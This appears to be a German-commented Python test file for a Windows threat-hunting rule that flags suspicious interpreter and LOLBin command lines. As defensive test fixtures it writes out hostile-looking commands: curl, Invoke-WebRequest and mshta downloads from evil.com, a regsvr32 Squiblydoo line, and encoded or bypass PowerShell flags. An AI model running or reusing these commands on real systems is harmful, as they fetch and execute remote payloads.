"""Tests für H10 — SuspiciousInterpreterHunt.

Erkennt process_context-Artefakte, bei denen ein bekannter Script-Interpreter /
LOLBin mit verdächtigen Flags oder aus einem User-Kontext ausgeführt wurde.

Scope:
  - Nur process_context-Artefakte (wie H9)
  - Commandline-Quelle: 'cmd:' aus pipe-separiertem value-String
  - Erkannte Muster:
      powershell.exe  + -EncodedCommand | -Enc | -ExecutionPolicy Bypass | -WindowStyle Hidden
      cmd.exe         + /c + Download-Muster (http, curl, wget, iwr, Invoke-WebRequest)
      wscript.exe     + beliebige Commandline (aus User-Kontext)
      cscript.exe     + beliebige Commandline (aus User-Kontext)
      mshta.exe       + beliebige Commandline
      rundll32.exe    + User-Pfad ODER externe URL
      regsvr32.exe    + /s + externe URL (/u /s http... = Squiblydoo)
  - Dedup per Commandline (case-insensitiv) — gleicher Befehl = ein Finding
  - Kein Malware-Claim — nur prüfwürdige Kommandozeile
  - Abgrenzung zu H9: H9 = riskanter Pfad; H10 = verdächtige Ausführungsart
  - Abgrenzung zu UnsignedProcessNetworkHunt: H10 erkennt Interpreter-Muster,
    unabhaengig von Signatur und Netzwerkstatus
"""

from __future__ import annotations

import unittest

from collectors.base_collector import CollectedArtifact
from findings import Finding
from hunting.suspicious_interpreter_hunt import (
    SuspiciousInterpreterHunt,
    _detect_suspicious_interpreter,
    _extract_commandline,
)

_TS = "2026-05-29T10:00:00"


# ── Hilfsfunktionen ──────────────────────────────────────────────────────────

def _make_process_artifact(
    name: str = "powershell.exe",
    cmd: str = "powershell.exe -EncodedCommand AAAA",
    exe_path: str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
) -> CollectedArtifact:
    value = (
        f"pid:1234 | signed:True | signer:Microsoft | parent:explorer.exe"
        f" | cmd:{cmd}"
        f" | user:Bob | path:{exe_path} | start:{_TS} | connection:NONE"
    )
    return CollectedArtifact(
        source="process",
        artifact_type="process_context",
        name=name,
        value=value,
        raw_ref=exe_path,
        timestamp=_TS,
    )


def _hunt(artifacts: list[CollectedArtifact]) -> list[Finding]:
    return SuspiciousInterpreterHunt().hunt(artifacts)


# ── Test-Klassen ──────────────────────────────────────────────────────────────


class TestSuspiciousInterpreterHuntPowerShell(unittest.TestCase):
    """PowerShell mit verdaechtigen Flags."""

    def test_encoded_command_creates_finding(self):
        art = _make_process_artifact(cmd="powershell.exe -EncodedCommand AAABBBCCC")
        self.assertEqual(len(_hunt([art])), 1)

    def test_enc_shorthand_creates_finding(self):
        art = _make_process_artifact(cmd="powershell -Enc AAABBB")
        self.assertEqual(len(_hunt([art])), 1)

    def test_execution_policy_bypass_creates_finding(self):
        art = _make_process_artifact(cmd="powershell.exe -ExecutionPolicy Bypass -File evil.ps1")
        self.assertEqual(len(_hunt([art])), 1)

    def test_ep_bypass_shorthand_creates_finding(self):
        art = _make_process_artifact(cmd="powershell -ep bypass -nop")
        self.assertEqual(len(_hunt([art])), 1)

    def test_windowstyle_hidden_creates_finding(self):
        art = _make_process_artifact(cmd="powershell.exe -WindowStyle Hidden -Command calc.exe")
        self.assertEqual(len(_hunt([art])), 1)

    def test_noprofile_alone_no_finding(self):
        """Nur -NoProfile ist kein ausreichendes Signal."""
        art = _make_process_artifact(cmd=r"powershell.exe -NoProfile -File C:\Scripts\backup.ps1")
        self.assertEqual(len(_hunt([art])), 0)

    def test_plain_powershell_no_finding(self):
        art = _make_process_artifact(cmd="powershell.exe")
        self.assertEqual(len(_hunt([art])), 0)


class TestSuspiciousInterpreterHuntCmdExe(unittest.TestCase):
    """cmd.exe mit Download-Mustern."""

    def test_cmd_with_http_creates_finding(self):
        art = _make_process_artifact(
            name="cmd.exe",
            cmd="cmd.exe /c curl http://evil.com/payload.exe -o C:\\Temp\\p.exe",
            exe_path=r"C:\Windows\System32\cmd.exe",
        )
        self.assertEqual(len(_hunt([art])), 1)

    def test_cmd_with_invoke_webrequest_creates_finding(self):
        art = _make_process_artifact(
            name="cmd.exe",
            cmd=r"cmd.exe /c powershell -c Invoke-WebRequest http://evil.com/payload.exe",
            exe_path=r"C:\Windows\System32\cmd.exe",
        )
        self.assertEqual(len(_hunt([art])), 1)

    def test_cmd_simple_dir_no_finding(self):
        art = _make_process_artifact(
            name="cmd.exe",
            cmd=r"cmd.exe /c dir C:\Temp",
            exe_path=r"C:\Windows\System32\cmd.exe",
        )
        self.assertEqual(len(_hunt([art])), 0)


class TestSuspiciousInterpreterHuntLOLBins(unittest.TestCase):
    """wscript, cscript, mshta, rundll32, regsvr32."""

    def test_wscript_creates_finding(self):
        art = _make_process_artifact(
            name="wscript.exe",
            cmd=r"wscript.exe C:\Users\Bob\AppData\Roaming\evil.vbs",
            exe_path=r"C:\Windows\System32\wscript.exe",
        )
        self.assertEqual(len(_hunt([art])), 1)

    def test_cscript_creates_finding(self):
        art = _make_process_artifact(
            name="cscript.exe",
            cmd=r"cscript.exe //nologo C:\Temp\payload.js",
            exe_path=r"C:\Windows\System32\cscript.exe",
        )
        self.assertEqual(len(_hunt([art])), 1)

    def test_mshta_creates_finding(self):
        art = _make_process_artifact(
            name="mshta.exe",
            cmd="mshta.exe http://evil.com/payload.hta",
            exe_path=r"C:\Windows\System32\mshta.exe",
        )
        self.assertEqual(len(_hunt([art])), 1)

    def test_rundll32_user_path_creates_finding(self):
        art = _make_process_artifact(
            name="rundll32.exe",
            cmd=r"rundll32.exe C:\Users\Bob\AppData\Roaming\evil.dll,EntryPoint",
            exe_path=r"C:\Windows\System32\rundll32.exe",
        )
        self.assertEqual(len(_hunt([art])), 1)

    def test_regsvr32_squiblydoo_creates_finding(self):
        """regsvr32 /s /u http:// ist klassisches Squiblydoo."""
        art = _make_process_artifact(
            name="regsvr32.exe",
            cmd="regsvr32.exe /s /u /i:http://evil.com/payload.sct scrobj.dll",
            exe_path=r"C:\Windows\System32\regsvr32.exe",
        )
        self.assertEqual(len(_hunt([art])), 1)

    def test_rundll32_system_dll_no_finding(self):
        """rundll32 mit System32-Pfad ohne User-Pfad ist sauber."""
        art = _make_process_artifact(
            name="rundll32.exe",
            cmd=r"rundll32.exe C:\Windows\System32\shell32.dll,OpenAs_RunDLL",
            exe_path=r"C:\Windows\System32\rundll32.exe",
        )
        self.assertEqual(len(_hunt([art])), 0)


class TestSuspiciousInterpreterHuntNoTrigger(unittest.TestCase):
    """Keine Findings fuer saubere oder irrelevante Artefakte."""

    def test_empty_commandline_no_finding(self):
        art = CollectedArtifact(
            source="process",
            artifact_type="process_context",
            name="notepad.exe",
            value="pid:1 | cmd: | path:C:\\Windows\\notepad.exe",
            raw_ref=r"C:\Windows\notepad.exe",
            timestamp=_TS,
        )
        self.assertEqual(len(_hunt([art])), 0)

    def test_wrong_artifact_type_skipped(self):
        art = CollectedArtifact(
            source="security_check",
            artifact_type="windows_service",
            name="wscript",
            value="cmd:wscript.exe evil.vbs",
            raw_ref=None,
            timestamp=_TS,
        )
        self.assertEqual(len(_hunt([art])), 0)

    def test_empty_artifact_list(self):
        self.assertEqual(_hunt([]), [])

    def test_generic_process_no_matching_interpreter(self):
        art = _make_process_artifact(
            name="notepad.exe",
            cmd=r"notepad.exe C:\Users\Bob\Documents\notes.txt",
            exe_path=r"C:\Windows\System32\notepad.exe",
        )
        self.assertEqual(len(_hunt([art])), 0)


class TestSuspiciousInterpreterHuntDedup(unittest.TestCase):
    """Deduplication per Commandline."""

    def test_same_commandline_twice_one_finding(self):
        art1 = _make_process_artifact(cmd="powershell.exe -EncodedCommand AAABBB")
        art2 = _make_process_artifact(cmd="powershell.exe -EncodedCommand AAABBB")
        self.assertEqual(len(_hunt([art1, art2])), 1)

    def test_different_commandlines_two_findings(self):
        art1 = _make_process_artifact(cmd="powershell.exe -EncodedCommand AAABBB")
        art2 = _make_process_artifact(
            name="wscript.exe",
            cmd=r"wscript.exe C:\Temp\evil.vbs",
            exe_path=r"C:\Windows\System32\wscript.exe",
        )
        self.assertEqual(len(_hunt([art1, art2])), 2)

    def test_dedup_case_insensitive(self):
        art1 = _make_process_artifact(cmd="POWERSHELL.EXE -ENCODEDCOMMAND AAABBB")
        art2 = _make_process_artifact(cmd="powershell.exe -encodedcommand aaabbb")
        self.assertEqual(len(_hunt([art1, art2])), 1)


class TestSuspiciousInterpreterHuntFindingQuality(unittest.TestCase):
    """Qualitaet eines einzelnen Findings."""

    def setUp(self):
        art = _make_process_artifact(cmd="powershell.exe -EncodedCommand AAABBB")
        self.finding = _hunt([art])[0]

    def test_rule_id(self):
        self.assertEqual(self.finding.rule_id, "hunt_suspicious_interpreter")

    def test_severity_is_warning(self):
        self.assertEqual(self.finding.severity, "warning")

    def test_confidence_is_medium(self):
        self.assertEqual(self.finding.confidence, "medium")

    def test_category_is_execution(self):
        self.assertEqual(self.finding.category, "execution")

    def test_finding_id_format(self):
        self.assertRegex(self.finding.finding_id, r"^H-SIH-\d{3}$")

    def test_no_forbidden_words(self):
        text = " ".join([
            self.finding.title,
            self.finding.summary,
            self.finding.recommendation or "",
        ]).lower()
        for word in ("malware", "infiziert", "kompromittiert", "gehackt", "virus", "trojan"):
            with self.subTest(word=word):
                self.assertNotIn(word, text)

    def test_evidence_contains_prozessname(self):
        titles = [e.title for e in self.finding.evidence]
        self.assertIn("Prozessname", titles)

    def test_evidence_contains_commandline(self):
        titles = [e.title for e in self.finding.evidence]
        self.assertIn("Commandline", titles)

    def test_evidence_contains_verdachtsgrund(self):
        titles = [e.title for e in self.finding.evidence]
        self.assertIn("Verdachtsgrund", titles)


class TestExtractCommandline(unittest.TestCase):
    """Unit-Tests fuer _extract_commandline()."""

    def _art(self, value: str) -> CollectedArtifact:
        return CollectedArtifact(
            source="process", artifact_type="process_context",
            name="test.exe", value=value, raw_ref=None, timestamp=_TS,
        )

    def test_extracts_cmd_segment(self):
        art = self._art("pid:1 | signed:True | cmd:powershell.exe -enc AAABBB | user:Bob | path:C:\\ps.exe")
        self.assertEqual(_extract_commandline(art), "powershell.exe -enc AAABBB")

    def test_empty_cmd_returns_empty(self):
        art = self._art("pid:1 | cmd: | path:C:\\ps.exe")
        self.assertEqual(_extract_commandline(art), "")

    def test_no_cmd_segment_returns_empty(self):
        art = self._art("pid:1 | signed:True | user:Bob")
        self.assertEqual(_extract_commandline(art), "")

    def test_cmd_with_pipe_chars_in_value(self):
        """cmd: darf Pipes in der eigentlichen Commandline enthalten wenn quoted."""
        art = self._art("pid:1 | cmd:powershell.exe -c Get-Process | path:C:\\ps.exe")
        result = _extract_commandline(art)
        # Erster cmd:-Teil nach dem Split wird zurückgegeben (bis zum nächsten | )
        self.assertIn("powershell.exe", result)


class TestDetectSuspiciousInterpreter(unittest.TestCase):
    """Unit-Tests fuer _detect_suspicious_interpreter()."""

    def test_encoded_command_detected(self):
        result = _detect_suspicious_interpreter("powershell.exe -EncodedCommand AAABBB")
        self.assertIsNotNone(result)

    def test_bypass_detected(self):
        result = _detect_suspicious_interpreter("powershell -ep bypass -nop")
        self.assertIsNotNone(result)

    def test_windowstyle_hidden_detected(self):
        result = _detect_suspicious_interpreter("powershell.exe -WindowStyle Hidden")
        self.assertIsNotNone(result)

    def test_wscript_detected(self):
        result = _detect_suspicious_interpreter(r"wscript.exe C:\Temp\evil.vbs")
        self.assertIsNotNone(result)

    def test_mshta_detected(self):
        result = _detect_suspicious_interpreter("mshta.exe http://evil.com/payload.hta")
        self.assertIsNotNone(result)

    def test_plain_powershell_not_detected(self):
        result = _detect_suspicious_interpreter("powershell.exe")
        self.assertIsNone(result)

    def test_cmd_simple_dir_not_detected(self):
        result = _detect_suspicious_interpreter(r"cmd.exe /c dir C:\Temp")
        self.assertIsNone(result)

    def test_returns_reason_string(self):
        result = _detect_suspicious_interpreter("powershell.exe -EncodedCommand AAABBB")
        self.assertIsInstance(result, str)
        self.assertGreater(len(result), 0)


class TestSuspiciousInterpreterHuntIntegration(unittest.TestCase):
    """Engine-Registrierung und End-to-End."""

    def test_default_engine_contains_suspicious_interpreter_hunt(self):
        from hunting.default_engine import build_default_hunt_engine
        engine = build_default_hunt_engine()
        hunt_types = [type(h).__name__ for h in engine._hunts]
        self.assertIn("SuspiciousInterpreterHunt", hunt_types)

    def test_mixed_clean_and_suspicious(self):
        arts = [
            _make_process_artifact("notepad.exe", r"notepad.exe C:\notes.txt",
                                   r"C:\Windows\System32\notepad.exe"),
            _make_process_artifact("powershell.exe", "powershell.exe -EncodedCommand AAABBB",
                                   r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
            _make_process_artifact("wscript.exe", r"wscript.exe C:\Temp\evil.vbs",
                                   r"C:\Windows\System32\wscript.exe"),
        ]
        findings = _hunt(arts)
        self.assertEqual(len(findings), 2)

    def test_h9_h10_orthogonal(self):
        """PowerShell aus AppData: H9 feuert auf Pfad, H10 feuert auf -enc Flag."""
        from hunting.suspicious_process_path_hunt import SuspiciousProcessPathHunt
        art = _make_process_artifact(
            name="powershell.exe",
            cmd="powershell.exe -EncodedCommand AAABBB",
            exe_path=r"C:\Users\Bob\AppData\Roaming\powershell.exe",
        )
        h9_findings = SuspiciousProcessPathHunt().hunt([art])
        h10_findings = SuspiciousInterpreterHunt().hunt([art])
        self.assertEqual(len(h9_findings), 1, "H9 soll AppData-Pfad erkennen")
        self.assertEqual(len(h10_findings), 1, "H10 soll -EncodedCommand erkennen")


if __name__ == "__main__":
    unittest.main()
